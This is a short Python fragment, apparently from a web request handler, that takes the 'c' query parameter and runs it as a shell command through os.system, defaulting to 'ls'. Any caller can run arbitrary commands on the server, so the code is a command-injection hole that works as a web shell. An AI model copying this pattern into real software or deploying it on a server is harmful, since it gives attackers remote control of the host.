import os
t = request.args['c']
cmd = t if t else 'ls'
os.system(cmd)
